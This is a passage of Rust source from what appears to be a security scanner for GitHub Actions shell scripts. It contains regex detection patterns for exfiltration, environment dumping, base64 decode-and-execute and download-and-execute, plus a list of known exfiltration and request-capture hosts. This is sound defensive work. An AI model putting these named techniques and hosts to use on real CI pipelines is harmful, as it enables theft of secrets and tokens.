    LazyLock::new(|| Regex::new(r"__GHAEXPR(\d+)__").expect("regex"));
static SECRET_EXPR: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)\bsecrets\b|github\.token|tojson\(\s*(?:secrets|github)\s*\)").expect("regex")
});
static GHA_EXPR: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"(?s)\$\{\{(.*?)\}\}").expect("regex"));

// Inline code (python -c, node -e, heredoc bodies).
static CODE_ENV_BULK: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(concat!(
        r"os\.environ\s*\)|os\.environ\.(?:copy|items|keys|values)\s*\(|dict\(\s*os\.environ|environ\s*\.items\(",
        r"|JSON\.stringify\(\s*process\.env\s*\)|Object\.(?:keys|entries|values|assign)\([^)]*process\.env",
        r"|\.\.\.process\.env\b|os\.Environ\(\)|\bENV\.to_h\b|%ENV\b"
    ))
    .expect("regex")
});
static CODE_NET: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(concat!(
        r"requests\.(?:post|put|patch)\b|urllib\.request|urlopen\s*\(|http\.client|httpx\.(?:post|put)\b",
        r"|aiohttp|\bfetch\s*\(|https?\.request\s*\(|axios\.(?:post|put)\b|XMLHttpRequest|socket\.(?:socket|connect)\b",
        r"|net\.Socket|Net::HTTP|LWP::|IO::Socket|Invoke-(?:WebRequest|RestMethod)"
    ))
    .expect("regex")
});
static CODE_DECODE_EXEC: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(concat!(
        r"(?:\bexec|\beval|Function)\s*\(.{0,300}?(?:b64decode|decodebytes|fromhex|zlib\.decompress|marshal\.loads|codecs\.decode",
        r"|Buffer\.from\(.{0,200}?base64|atob\()"
    ))
    .expect("regex")
});

// Raw-text backstops.
static RAW_DECODE_EXEC: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(concat!(
        r"(?i)(?:base(?:64|32)\s+(?:-[a-z]*d[a-z]*|--decode)|xxd\s+-[a-z]*r|openssl\s+(?:enc\s+)?[^|\n]*-d\b)",
        r"[^|\n]*\|\s*(?:sudo\s+(?:-\S+\s+)*)?(?:(?:ba|z|da|k)?sh|python[0-9.]*|perl|ruby|node|php)\b"
    ))
    .expect("regex")
});
static RAW_DEV_TCP: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"/dev/(?:tcp|udp)/").expect("regex"));
static RAW_IFS: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"\$\{IFS\}|\$IFS\b").expect("regex"));
static RAW_UPLOAD_FLAG: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)\s(?:-X\s*(?:POST|PUT)|--data\S*|-d\s|-F\s|--form|--upload-file|-T\s|--post-(?:data|file))")
        .expect("regex")
});
static PS_UPLOAD: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)\b(?:Invoke-WebRequest|Invoke-RestMethod|iwr|irm)\b[^\n]*-Method\s+['\x22]?(?:Post|Put)")
        .expect("regex")
});
static PS_ENV_DUMP: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"(?i)\b(?:Get-ChildItem|gci|dir|ls)\s+env:|\[Environment\]::GetEnvironmentVariables\(",
    )
    .expect("regex")
});
static PS_DECODE_EXEC: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)FromBase64String[^\n]*\b(?:iex|Invoke-Expression)\b|\b(?:iex|Invoke-Expression)\b[^\n]*FromBase64String|-(?:EncodedCommand|enc|ec)\s+[A-Za-z0-9+/=]{20,}")
        .expect("regex")
});
/// `irm https://… | iex`, `iex (irm https://…)`, `iex ((New-Object …).DownloadString('…'))`.
static PS_DOWNLOAD_EXEC: LazyLock<Regex> = LazyLock::new(|| {
    const GET: &str = r"\b(?:irm|iwr|Invoke-RestMethod|Invoke-WebRequest|DownloadString)\b";
    const EXEC: &str = r"\b(?:iex|Invoke-Expression)\b";
    Regex::new(&format!(r"(?i){GET}[^\n]*\|\s*{EXEC}|{EXEC}[^\n]*{GET}")).expect("regex")
});
static URL: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r#"(?i)https?://[^\s'"()]+"#).expect("regex"));

// Suppression (S4).
static SET_PLUS_E: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"(?m)^\s*set\s+(?:-[a-zA-Z]*\s+)*\+[a-zA-Z]*e").expect("regex"));
static LINE_SUPPRESS: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(concat!(
        r"\|\|\s*(?:true|:)(?:\s|$|;|\))|;\s*true\s*(?:#.*)?$|\|\|\s*exit\s+0\b",
        r"|2>\s*/dev/null|&>\s*/dev/null|>\s*/dev/null\s+2>&1",
        r"|\bcurl\b[^\n]*\s(?:-[a-zA-Z]*k[a-zA-Z]*|--insecure)\b|verify\s*=\s*False|_create_unverified_context"
    ))
    .expect("regex")
});

// Hosts. Full IOC feeds come in a later milestone; this is the built-in seed list.
pub(crate) const EXFIL_HOSTS: &[&str] = &[
    "webhook.site",
    "webhook.cool",
    "pipedream.net",
    "requestbin.com",
    "requestbin.net",
    "requestcatcher.com",
    "requestrepo.com",
    "beeceptor.com",
    "mockbin.org",
    "hookbin.com",
    "postb.in",
    "ptsv2.com",
    "ptsv3.com",
    "ngrok.io",
    "ngrok-free.app",
    "ngrok.app",
    "ngrok.dev",
    "lhr.life",
    "localhost.run",
    "serveo.net",
    "loca.lt",
    "trycloudflare.com",
    "interact.sh",
    "oast.pro",
    "oast.live",
    "oast.site",
    "oast.online",
    "oast.fun",
    "oast.me",
    "oastify.com",
    "burpcollaborator.net",
    "canarytokens.com",
    "dnslog.cn",
    "ceye.io",
    "pastebin.com",
    "paste.ee",
    "hastebin.com",
    "transfer.sh",
    "ix.io",
    "termbin.com",
    "plesk.page",
    "api.telegram.org",
    "euploading.com",
];
const INSTALLER_HOSTS: &[&str] = &[
    "sh.rustup.rs",
    "rustup.rs",
    "get.docker.com",
    "install.python-poetry.org",
    "astral.sh",
    "bun.sh",
    "deb.nodesource.com",
    "rpm.nodesource.com",
    "get.helm.sh",
    "get.pnpm.io",
    "install.determinate.systems",
    "nixos.org",
    "deno.land",
    "get.k3s.io",
    "sdk.cloud.google.com",
    "get.sdkman.io",
    "sh.vector.dev",
    "pyenv.run",
    "install.julialang.org",
    "get.rvm.io",
    "uploader.codecov.io",
    "cli.codecov.io",
];
const SUSPICIOUS_DOWNLOAD_HOSTS: &[&str] = &["gist.githubusercontent.com", "gist.github.com"];
const DOWNLOAD_EXEC: &str = "Remote code is downloaded and executed";
/// A URL with the version numbers in its path removed: moving to another release of the
/// same program is not a new capability. The host stays as it is (`203.0.113.5`).
fn without_version(url: &str) -> String {
    let host = url.find("://").map_or(0, |i| i + 3);
    let path = url[host..].find('/').map_or(url.len(), |i| host + i);
    format!("{}{}", &url[..path], VERSION.replace_all(&url[path..], "#"))
}

static VERSION: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"\d+(?:\.\d+)+(?:-?(?:rc|alpha|beta)[.\d]*)?").expect("regex"));
const GITHUB_HOSTS: &[&str] = &["api.github.com", "uploads.github.com", "github.com"];

#[derive(Debug, Clone, PartialEq)]
enum Dest {
    Exfil(String),
    RawIp(String),
    PlainHttp(String),
    SecretUrl,
    Local,
    GitHub,
    Other(String),
    Unknown,
}

impl Dest {
    fn describe(&self) -> String {
        match self {
            Dest::Exfil(h) => format!("{h} (known request-capture/exfiltration service)"),
            Dest::RawIp(h) => format!("{h} (raw IP address)"),
            Dest::PlainHttp(h) => format!("{h} (unencrypted http)"),
            Dest::SecretUrl => "a URL stored in a secret".into(),
            Dest::Local => "localhost".into(),
            Dest::GitHub => "the GitHub API".into(),
            Dest::Other(h) => h.clone(),
            Dest::Unknown => "an address only known at run time".into(),
        }
    }

    fn suspicious(&self) -> bool {
        matches!(self, Dest::Exfil(_) | Dest::RawIp(_) | Dest::PlainHttp(_))
    }
}

pub(crate) fn host_matches(host: &str, list: &[&str]) -> bool {
    list.iter()
        .any(|d| host == *d || host.ends_with(&format!(".{d}")))
}

static BARE_IP: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"^(?:\d{1,3}\.){3}\d{1,3}(?::\d+)?(?:/|$)").expect("regex"));
static BARE_HOST_PATH: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"^[A-Za-z0-9-]+(?:\.[A-Za-z0-9-]+)*\.[A-Za-z]{2,}(?::\d+)?/").expect("regex")
});

/// `github.com/owner/repo` of a URL on github.com.
fn github_repo(url: &str) -> Option<String> {
    let rest = url.split_once("://").map_or(url, |(_, r)| r);
    let mut parts = rest.split('/');
    let (host, owner, repo) = (parts.next()?, parts.next()?, parts.next()?);
    (host == "github.com" && !owner.is_empty())
        .then(|| format!("github.com/{owner}/{}", repo.trim_end_matches(".git")))
}

/// The part of a URL that says who is behind it: the host and, where one host serves
/// everybody, the owner and repository. `None` when that is not known.
fn site(url: &str) -> Option<&str> {
    const SHARED: &[&str] = &[
        "github.com",
        "raw.githubusercontent.com",
        "gist.githubusercontent.com",
        "codeload.github.com",
        "gitlab.com",
        "bitbucket.org",
        "storage.googleapis.com",
        "s3.amazonaws.com",
        "registry.npmjs.org",
    ];
    let start = url.find("://")? + 3;
    let mut ends = url[start..].match_indices('/').map(|(i, _)| start + i);
    let host_end = ends.next()?;
    let end = if SHARED.contains(&&url[start..host_end]) {
        ends.next()?;
        ends.next()?
    } else {
        host_end
    };
    // `..` in the rest of the path could lead anywhere on the host.
    let climbs = url.contains("..") || url.to_ascii_lowercase().contains("%2e");
    let known = |s: &&str| !s.contains(['$', '@']) && !s.contains("__GHAEXPR");
    Some(&url[..end]).filter(known).filter(|_| !climbs)
}

fn looks_like_url(s: &str) -> bool {
    s.contains("://")
        || s.starts_with("__GHAEXPR")
        || BARE_IP.is_match(s)
        || BARE_HOST_PATH.is_match(s)
}

// ---------------------------------------------------------------------------------------
// Analyzer
// ---------------------------------------------------------------------------------------

struct Hit(ShellHit);

impl Hit {
    fn new(
        rule: &'static str,
        severity: Severity,
        cap: Capability,
        line: usize,
        title: &str,
    ) -> Self {
        Hit(ShellHit {
            rule,
            severity,
            capability: cap,
            line,
            title: title.to_string(),
            evidence: String::new(),
            reasons: Vec::new(),
            key: String::new(),
            places: Vec::new(),
        })
    }

    fn evidence(mut self, ev: &str) -> Self {
        self.0.evidence = one_line(ev, 200);
        self.0.key.clone_from(&self.0.evidence);
        self
    }

    fn key(mut self, key: String) -> Self {
        self.0.key = key;
        self
    }

    fn because(mut self, r: impl Into<String>) -> Self {
        self.0.reasons.push(r.into());
        self
    }
}

#[derive(Default, Clone, Copy)]
struct Facts {
    sensitive_source: bool,
    /// Explicitly echoes a secret or token (not just a generic environment dump).
    secret_echo: bool,
    env_dump: bool,
    decoder: bool,
    encoder: bool,
    upload: bool,
    stdin_exec: bool,
    download: bool,
}

impl Facts {
    fn merge(&mut self, o: Facts) {
        self.sensitive_source |= o.sensitive_source;
        self.secret_echo |= o.secret_echo;
        self.env_dump |= o.env_dump;
        self.decoder |= o.decoder;
        self.encoder |= o.encoder;
        self.upload |= o.upload;
        self.stdin_exec |= o.stdin_exec;
        self.download |= o.download;
    }
}

enum Payload {
    Stdin,
    File(String),
    Literal(String),
}

struct Upload {
    payloads: Vec<Payload>,
    headers: Vec<String>,
    url: Option<String>,
}

struct Analyzer {
    exprs: Vec<String>,
    sensitive_vars: HashSet<String>,
    sensitive_files: HashSet<String>,
    decoded_files: HashSet<String>,
    /// Variables assigned a constant (`OOB="https://…"`), so destinations like
    /// `"$OOB/full"` can be resolved.
    var_values: HashMap<String, String>,
    hits: Vec<ShellHit>,
}

impl Analyzer {
    fn new(ctx: &ShellContext) -> Self {
        let mut sensitive_vars = ctx.sensitive_vars.clone();
        for v in [
            "GITHUB_TOKEN",
            "ACTIONS_RUNTIME_TOKEN",
            "ACTIONS_ID_TOKEN_REQUEST_TOKEN",
        ] {
            sensitive_vars.insert(v.to_string());
        }
        Analyzer {
            exprs: Vec::new(),
            sensitive_vars,
            sensitive_files: HashSet::new(),
            decoded_files: HashSet::new(),
            var_values: ctx
                .env
                .iter()
                .filter(|(_, v)| !v.contains("${{"))
                .map(|(k, v)| (k.clone(), v.clone()))
                .collect(),
            hits: Vec::new(),
        }
    }

    fn hit(&mut self, h: Hit) {
        self.hits.push(h.0);
    }

    fn substitute_exprs(&mut self, script: &str) -> String {
        let mut out = String::with_capacity(script.len());
        let mut last = 0;
        for caps in GHA_EXPR.captures_iter(script) {
            let (Some(m), Some(inner)) = (caps.get(0), caps.get(1)) else {
                continue;
            };
            out.push_str(&script[last..m.start()]);
            out.push_str(&format!("__GHAEXPR{}__", self.exprs.len()));
            self.exprs.push(inner.as_str().trim().to_string());
            last = m.end();
        }
        out.push_str(&script[last..]);
        out
    }

    fn is_sensitive_text(&self, text: &str) -> bool {
        for c in EXPR_PLACEHOLDER.captures_iter(text) {
            if let Some(e) = c
                .get(1)
                .and_then(|n| n.as_str().parse::<usize>().ok())
                .and_then(|n| self.exprs.get(n))
                && SECRET_EXPR.is_match(e)
            {
                return true;
            }
        }
        for c in VAR_REF.captures_iter(text) {
            if let Some(name) = c.get(1).map(|m| m.as_str())
                && (self.sensitive_vars.contains(name) || SECRETY_NAME.is_match(name))
            {
                return true;
            }
        }
        text.contains("$(env")
            || text.contains("$(printenv")
            || text.contains("`env`")
            || OIDC.is_match(text)
    }

    fn expr_is_secret(&self, text: &str) -> bool {
        EXPR_PLACEHOLDER.captures_iter(text).any(|c| {
            c.get(1)
                .and_then(|n| n.as_str().parse::<usize>().ok())
                .and_then(|n| self.exprs.get(n))
                .is_some_and(|e| SECRET_EXPR.is_match(e))
        })
    }

    /// Substitute variables that were assigned constants earlier in the script.
    fn expand_vars(&self, text: &str) -> String {
        VAR_REF
            .replace_all(text, |c: &regex::Captures| {
                let name = c.get(1).map(|m| m.as_str()).unwrap_or_default();
                match self.var_values.get(name) {
                    Some(v) => v.clone(),
                    None => c.get(0).map(|m| m.as_str().to_string()).unwrap_or_default(),
                }
            })
            .replace("}/", "/")
    }

    fn classify_dest(&self, url: Option<&str>) -> Dest {
        let Some(url) = url else { return Dest::Unknown };
        let expanded = self.expand_vars(url);
        let url = expanded.as_str();
        if self.expr_is_secret(url) {
            return Dest::SecretUrl;
        }
        let plain_http = url.to_ascii_lowercase().starts_with("http://");
        let rest = url.split_once("://").map(|(_, r)| r).unwrap_or(url);
        let host_port = rest.split(['/', '?', '#']).next().unwrap_or("");
        let host_port = host_port.rsplit('@').next().unwrap_or(host_port);
        let host = if host_port.starts_with('[') {
            host_port
                .trim_start_matches('[')
                .split(']')
                .next()
                .unwrap_or("")
                .to_string()
        } else {
            host_port
                .split(':')
                .next()
                .unwrap_or("")
                .to_ascii_lowercase()
        };
        if host.is_empty() || host.contains('$') || host.contains("__GHAEXPR") {
            return Dest::Unknown;
        }
        if host == "localhost" || host.starts_with("127.") || host == "::1" || host == "0.0.0.0" {
            return Dest::Local;
        }
        if host.parse::<std::net::IpAddr>().is_ok() {
            return Dest::RawIp(host);
        }
        if host_matches(&host, EXFIL_HOSTS)
            || ((host == "discord.com" || host == "discordapp.com")
                && url.contains("/api/webhooks"))
        {
            return Dest::Exfil(host);
        }
        if plain_http {
            return Dest::PlainHttp(host);
        }
        if host_matches(&host, GITHUB_HOSTS) {
            return Dest::GitHub;
        }
        Dest::Other(host)
    }

    fn facts(&self, cmd: &Cmd) -> Facts {
        let mut f = Facts::default();
        if let Some(group) = &cmd.group {
            for pl in group {
                for c in &pl.elems {
                    f.merge(self.facts(c));
                }
            }
        }
        let heredoc_sensitive = cmd.redirects.iter().any(|r| {
            r.stdin_text
                .as_deref()
                .is_some_and(|t| self.is_sensitive_text(t))
        });
        let Some(v) = view(cmd) else {
            f.sensitive_source |= heredoc_sensitive;
            return f;
        };
        let env_dump = self.env_dump_kind(&v).is_some();
        let mem = cmd.words.iter().any(|w| MEM_SCRAPE.is_match(&w.text));
        let cred = v.args.iter().any(|a| CRED_PATH.is_match(&a.text))
            || cmd
                .redirects
                .iter()
                .any(|r| r.op == "<" && CRED_PATH.is_match(&r.target));
        let echo_sensitive =
            matches!(
                v.name.as_str(),
                "echo" | "printf" | "cat" | "jq" | "tee" | "sed" | "awk"
            ) && (v.args.iter().any(|a| {
                self.is_sensitive_text(&a.text) || self.sensitive_files.contains(&a.text)
            }) || heredoc_sensitive);
        f.env_dump |= env_dump;
        f.secret_echo |= echo_sensitive || heredoc_sensitive;
        f.sensitive_source |= env_dump || mem || cred || echo_sensitive;
        f.decoder |= is_decoder(&v);
        f.encoder |= is_encoder(&v);
        f.upload |= self.upload_info(&v).is_some()
            || cmd
                .redirects
                .iter()
                .any(|r| RAW_DEV_TCP.is_match(&r.target));
        f.stdin_exec |= reads_program_from_stdin(&v);
        f.download |= self.download_url(&v).is_some();
        f
    }

    fn env_dump_kind(&self, v: &View) -> Option<&'static str> {
        let positional = v.args.iter().filter(|a| !a.text.starts_with('-')).count();
        let flags: Vec<&str> = v
            .args
            .iter()
            .map(|a| a.text.as_str())
            .filter(|a| a.starts_with('-'))
            .collect();
        if v.args.iter().any(|a| PROC_ENVIRON.is_match(&a.text)) {
            return Some("/proc/*/environ");
        }
        match v.name.as_str() {
            "env" | "printenv" if positional == 0 => Some("full environment"),
            "export" if positional == 0 && flags.iter().all(|f| *f == "-p") => {
                Some("exported variables")
            }
            "set" if v.args.is_empty() => Some("all shell variables"),
            "declare" | "typeset"
                if positional == 0
                    && !flags.is_empty()
                    && flags
                        .iter()
                        .all(|f| matches!(*f, "-p" | "-x" | "-px" | "-xp")) =>
            {
                Some("declared variables")
            }
            "compgen" if flags.iter().any(|f| *f == "-v" || *f == "-e") => Some("variable names"),
            _ => None,
        }
    }

    fn upload_info(&self, v: &View) -> Option<Upload> {
        let args: Vec<&str> = v.args.iter().map(|a| a.text.as_str()).collect();
        let mut up = Upload {
            payloads: Vec::new(),
            headers: Vec::new(),
            url: None,
        };
        let mut method_upload = false;
        match v.name.as_str() {
            "curl" => {
                const LONG_WITH_VAL: &[&str] = &[
                    "--output",
                    "--user",
                    "--user-agent",
                    "--referer",
                    "--cookie",
                    "--cookie-jar",
                    "--max-time",
                    "--connect-timeout",
                    "--retry",
                    "--retry-delay",
                    "--retry-max-time",
                    "--proto",
                    "--proto-redir",
                    "--cacert",
                    "--cert",
                    "--key",
                    "--write-out",
                    "--limit-rate",
                    "--resolve",
                    "--connect-to",
                    "--proxy",
                    "--max-filesize",
                    "--range",
                    "--interface",
                    "--dns-servers",
                    "--config",
                    "--variable",
                    "--oauth2-bearer",
                    "--proxy-user",
                    "--aws-sigv4",
                    "--unix-socket",
                    "--expect100-timeout",
                ];
                let mut i = 0;
                while i < args.len() {
                    let a = args[i];
                    i += 1;
                    if let Some(long) = a.strip_prefix("--") {
                        let (flag, inline) = match long.split_once('=') {
                            Some((f, v)) => (format!("--{f}"), Some(v.to_string())),
                            None => (a.to_string(), None),
                        };
                        let take = |i: &mut usize| -> String {
                            inline.clone().unwrap_or_else(|| {
                                let v = args.get(*i).copied().unwrap_or("").to_string();
                                *i += 1;
                                v
                            })
                        };
                        match flag.as_str() {
                            "--data" | "--data-binary" | "--data-raw" | "--data-ascii"
                            | "--json" => {
                                let val = take(&mut i);
                                up.payloads.push(data_payload(&val, flag == "--data-raw"));
                            }
                            "--data-urlencode" => {
                                let val = take(&mut i);
                                up.payloads.push(urlencode_payload(&val));
                            }
                            "--form" | "--form-string" => {
                                let val = take(&mut i);
                                up.payloads
                                    .push(form_payload(&val, flag == "--form-string"));
                            }
                            "--upload-file" => {
                                let val = take(&mut i);
                                up.payloads.push(file_or_stdin(&val));
                            }
                            "--header" => up.headers.push(take(&mut i)),
                            "--request" => method_upload |= is_upload_method(&take(&mut i)),
                            "--url" => up.url = Some(take(&mut i)),
                            f if LONG_WITH_VAL.contains(&f) => {
                                take(&mut i);
                            }
                            _ => {}
                        }
                    } else if a.starts_with('-') && a.len() > 1 {
                        let cluster: Vec<char> = a[1..].chars().collect();
                        for (k, ch) in cluster.iter().enumerate() {
                            if "dFTHXouAeEbcCKrwyYzmxU".contains(*ch) {
                                let rest: String = cluster[k + 1..].iter().collect();
                                let val = if rest.is_empty() {
                                    let v = args.get(i).copied().unwrap_or("").to_string();
                                    i += 1;
                                    v
                                } else {
                                    rest
                                };
                                match ch {
                                    'd' => up.payloads.push(data_payload(&val, false)),
                                    'F' => up.payloads.push(form_payload(&val, false)),
                                    'T' => up.payloads.push(file_or_stdin(&val)),
                                    'H' => up.headers.push(val),
                                    'X' => method_upload |= is_upload_method(&val),
                                    _ => {}
                                }
                                break;
                            }
                        }
                    } else if up.url.is_none() {
                        // Every positional curl argument is a URL.
                        up.url = Some(a.to_string());
                    }
                }
            }
            "wget" => {
                let mut i = 0;
                while i < args.len() {
                    let a = args[i];
                    i += 1;
                    let (flag, inline) = match a.split_once('=') {
                        Some((f, v)) if f.starts_with("--") => (f, Some(v.to_string())),
                        _ => (a, None),
                    };
                    let take = |i: &mut usize| -> String {
                        inline.clone().unwrap_or_else(|| {
                            let v = args.get(*i).copied().unwrap_or("").to_string();
                            *i += 1;
                            v
                        })
                    };
                    match flag {
                        "--post-data" | "--body-data" => {
                            up.payloads.push(Payload::Literal(take(&mut i)))
                        }
                        "--post-file" | "--body-file" => {
                            up.payloads.push(file_or_stdin(&take(&mut i)))
                        }
                        "--method" => method_upload |= is_upload_method(&take(&mut i)),
                        "--header" => up.headers.push(take(&mut i)),
                        _ if up.url.is_none() && !a.starts_with('-') => {
                            up.url = Some(a.to_string())
                        }
                        _ => {}
                    }
                }
            }
            "nc" | "ncat" | "netcat" | "socat" | "telnet" => {
                if args
                    .iter()
                    .any(|a| *a == "-l" || *a == "--listen" || a.starts_with("-l"))
                {
                    return None;
                }
                up.payloads.push(Payload::Stdin);
                up.url = args
                    .iter()
                    .find(|a| !a.starts_with('-'))
                    .map(|s| s.to_string());
            }
            _ => return None,
        }
        if up.payloads.is_empty() && !method_upload {
            return None;
        }
        Some(up)
    }

    /// For a download whose body goes to stdout: the URL.
    fn download_url(&self, v: &View) -> Option<String> {
        let args: Vec<&str> = v.args.iter().map(|a| a.text.as_str()).collect();
        let url = args
            .iter()
            .find(|a| looks_like_url(&self.expand_vars(a)))
            .map(|s| s.to_string());
        match v.name.as_str() {
            "curl" => {
                if self.upload_info(v).is_some() {
                    return None;
                }
                let to_file = args.iter().any(|a| {
                    *a == "-o"
                        || *a == "-O"
                        || *a == "--output"
                        || *a == "--remote-name"
                        || a.starts_with("--output=")
                        || (a.starts_with('-')
                            && !a.starts_with("--")
                            && (a.ends_with('o') || a.contains('O')))
                });
                if to_file { None } else { url }
            }
            "wget" => {
                let stdout = args.windows(2).any(|w| {
                    (w[0] == "-O" || w[0].ends_with("qO")) && (w[1] == "-" || w[1] == "/dev/stdout")
                }) || args
                    .iter()
                    .any(|a| *a == "-O-" || a.ends_with("qO-") || *a == "--output-document=-");
                if stdout { url } else { None }
            }
            _ => None,
        }
    }

    // -- pass 1: taint ------------------------------------------------------------------

    fn collect(&mut self, text: &str, depth: usize) {
        if depth > MAX_DEPTH {
            return;
        }
        let (pls, _, heredocs) = lex(text);
        self.collect_pipelines(&pls, depth);
        for body in heredocs.values() {
            self.collect(body, depth + 1);
        }
    }

    fn collect_pipelines(&mut self, pls: &[Pipeline], depth: usize) {
        for pl in pls {
            let mut upstream_sensitive = false;
            let mut upstream_decoder = false;
            for cmd in &pl.elems {
                if let Some(g) = &cmd.group {
                    self.collect_pipelines(g, depth);
                }
                let f = self.facts(cmd);
                let v = view(cmd);
                // Assignments: VAR=$(…sensitive…) taints VAR.
                let assigns: Vec<&Word> = match &v {
                    Some(v) => v.assigns.clone(),
                    None => cmd
                        .words
                        .iter()
                        .filter(|w| is_assignment(&w.text))
                        .collect(),
                };
                let export_args: Vec<&Word> = match &v {
                    Some(v)
                        if v.name == "export"
                            || v.name == "declare"
                            || v.name == "local"
                            || v.name == "readonly" =>
                    {
                        v.args
                            .iter()
                            .copied()
                            .filter(|w| is_assignment(&w.text))
                            .collect()
                    }
                    _ => Vec::new(),
                };
                for w in assigns.into_iter().chain(export_args) {
                    let Some((name, value)) = w.text.split_once('=') else {
                        continue;
                    };
                    let name = name.trim_end_matches('+');
                    let sub_sensitive = w
                        .subs
                        .iter()
                        .any(|s| self.text_is_sensitive_source(s, depth));
                    if self.is_sensitive_text(value) || sub_sensitive {
                        self.sensitive_vars.insert(name.to_string());
                    }
                    if w.subs.is_empty() && !value.contains('$') {
                        self.var_values.insert(name.to_string(), value.to_string());
                    }
                }
                // Files written from sensitive sources / decoders.
                let sensitive_here = f.sensitive_source
                    || (upstream_sensitive && v.as_ref().is_some_and(|v| v.name == "tee"));
                let decoder_here = f.decoder || upstream_decoder;
                for r in &cmd.redirects {
                    if r.writes_stdout() && !r.target.is_empty() && r.target != "/dev/null" {
                        if sensitive_here || upstream_sensitive {
                            self.sensitive_files.insert(r.target.clone());
                        }
                        if decoder_here {
                            self.decoded_files.insert(r.target.clone());
                        }
                    }
                }
                if let Some(v) = &v
                    && v.name == "tee"
                {
                    for a in v.args.iter().filter(|a| !a.text.starts_with('-')) {
                        if upstream_sensitive {
                            self.sensitive_files.insert(a.text.clone());
                        }
                        if upstream_decoder {
                            self.decoded_files.insert(a.text.clone());
                        }
                    }
                }
                upstream_sensitive |= f.sensitive_source;
                upstream_decoder |= f.decoder;
                // Recurse into nested scripts.
                for s in cmd.all_subs().cloned().collect::<Vec<_>>() {
                    self.collect(&s, depth + 1);
                }
                if let Some(v) = &v
                    && let Some(code) = inline_code(v)
                    && SHELLS.contains(&v.name.as_str())
                {
                    let code = code.to_string();
                    self.collect(&code, depth + 1);
                }
            }
        }
    }

    /// Does this (sub)script produce sensitive output? Used for `VAR=$(…)` taint.
    fn text_is_sensitive_source(&self, text: &str, depth: usize) -> bool {
        if depth > MAX_DEPTH {
            return false;
        }
        if self.is_sensitive_text(text) || CODE_ENV_BULK.is_match(text) || CRED_PATH.is_match(text)
        {
            return true;
        }
        let (pls, _, _) = lex(text);
        pls.iter()
            .any(|pl| pl.elems.iter().any(|c| self.facts(c).sensitive_source))
    }

    // -- pass 2: detection --------------------------------------------------------------

    fn detect(&mut self, text: &str, base_line: usize, nested: bool, depth: usize) {
        if depth > MAX_DEPTH {
            return;
        }
        let (pls, chars, heredocs) = lex(text);
        self.detect_pipelines(&pls, &chars, base_line, nested, depth, false);
        for ((line, _), body) in &heredocs {
            let l = if nested { base_line } else { base_line + line };
            self.detect(body, l, true, depth + 1);
            self.inline_code_hits(body, l, body);
        }
    }

    /// `sink_upload`: the output of these pipelines is piped into an upload by an
    /// enclosing pipeline (e.g. `{ env; } | curl --data-binary @- …`).
    fn detect_pipelines(
        &mut self,
        pls: &[Pipeline],
        chars: &[char],
        base_line: usize,
        nested: bool,
        depth: usize,
        sink_upload: bool,
    ) {
        for pl in pls {
            let line = if nested {
                base_line
            } else {
                base_line + pl.line
            };
            let evidence: String = chars[pl.start.min(chars.len())..pl.end.min(chars.len())]
                .iter()
                .collect();
            let facts: Vec<Facts> = pl.elems.iter().map(|c| self.facts(c)).collect();

            for (j, cmd) in pl.elems.iter().enumerate() {
                // `case "$1" in env)` names a value, not a command.
                if cmd.pattern {
                    continue;
                }
                let upstream = facts[..j].iter().fold(Facts::default(), |mut a, f| {
                    a.merge(*f);
                    a
                });
                let downstream_upload = sink_upload || facts[j + 1..].iter().any(|f| f.upload);
                if let Some(g) = &cmd.group {
                    self.detect_pipelines(g, chars, base_line, nested, depth, downstream_upload);
                }
                let cmd_line = if nested {
                    base_line
                } else {
                    base_line + cmd.line
                };
                self.detect_cmd(
                    cmd,
                    &upstream,
                    downstream_upload,
                    cmd_line,
                    &evidence,
                    nested,
                    depth,
                );

                // Pipeline shapes.
                if facts[j].stdin_exec {
                    if upstream.decoder {
                        self.hit(
                            Hit::new(
                                "S5",
                                Severity::Critical,
                                Capability::DecodeExec,
                                line,
                                "Decoded data is executed",
                            )
                            .evidence(&evidence)
                            .because(
                                "an encoded blob is decoded and piped straight into an interpreter",
                            ),
                        );
                    } else if upstream.download {
                        let url = pl.elems[..j]
                            .iter()
                            .filter_map(|c| view(c).and_then(|v| self.download_url(&v)))
                            .next();
                        self.download_exec_hit(url.as_deref(), line, &evidence);
                    }
                }
                // Encoders defeat masking for anything; text rewrites (sed 's/./& /g') only
                // matter for explicit secrets, since env dumps are often just filtered.
                let to_log = pl.elems[j..].iter().all(is_log_transform);
                let defeats_masking =
                    facts[j].encoder || (is_log_transform(cmd) && upstream.secret_echo);
                if defeats_masking
                    && to_log
                    && upstream.sensitive_source
                    && !downstream_upload
                    && !nested
                {
                    let redirected = cmd
                        .redirects
                        .iter()
                        .any(|r| r.writes_stdout() && r.target != "/dev/null");
                    if !redirected {
                        self.hit(
                            Hit::new("S7", Severity::High, Capability::EnvReadBulk, line, "Secret or environment data is encoded into the log")
                                .evidence(&evidence)
                                .because("encoding defeats GitHub's secret masking, so the values become readable in the job log"),
                        );
                    }
                }
            }
        }
    }

    #[allow(clippy::too_many_arguments)]
    fn detect_cmd(
        &mut self,
        cmd: &Cmd,
        upstream: &Facts,
        downstream_upload: bool,
        line: usize,
        evidence: &str,
        nested: bool,
        depth: usize,
    ) {
        let Some(v) = view(cmd) else {
            for s in cmd.all_subs().cloned().collect::<Vec<_>>() {
                self.detect(&s, line, true, depth + 1);
            }
            return;
        };

        if v.name_escaped {
            self.hit(
                Hit::new(
                    "S5",
                    Severity::High,
                    Capability::Obfuscation,
                    line,
                    "Command name is hidden with escape sequences",
                )
                .evidence(evidence)
                .because(format!("`{}` is spelled with $'\\x..' escapes", v.name)),
            );
        }

        // Uploads.
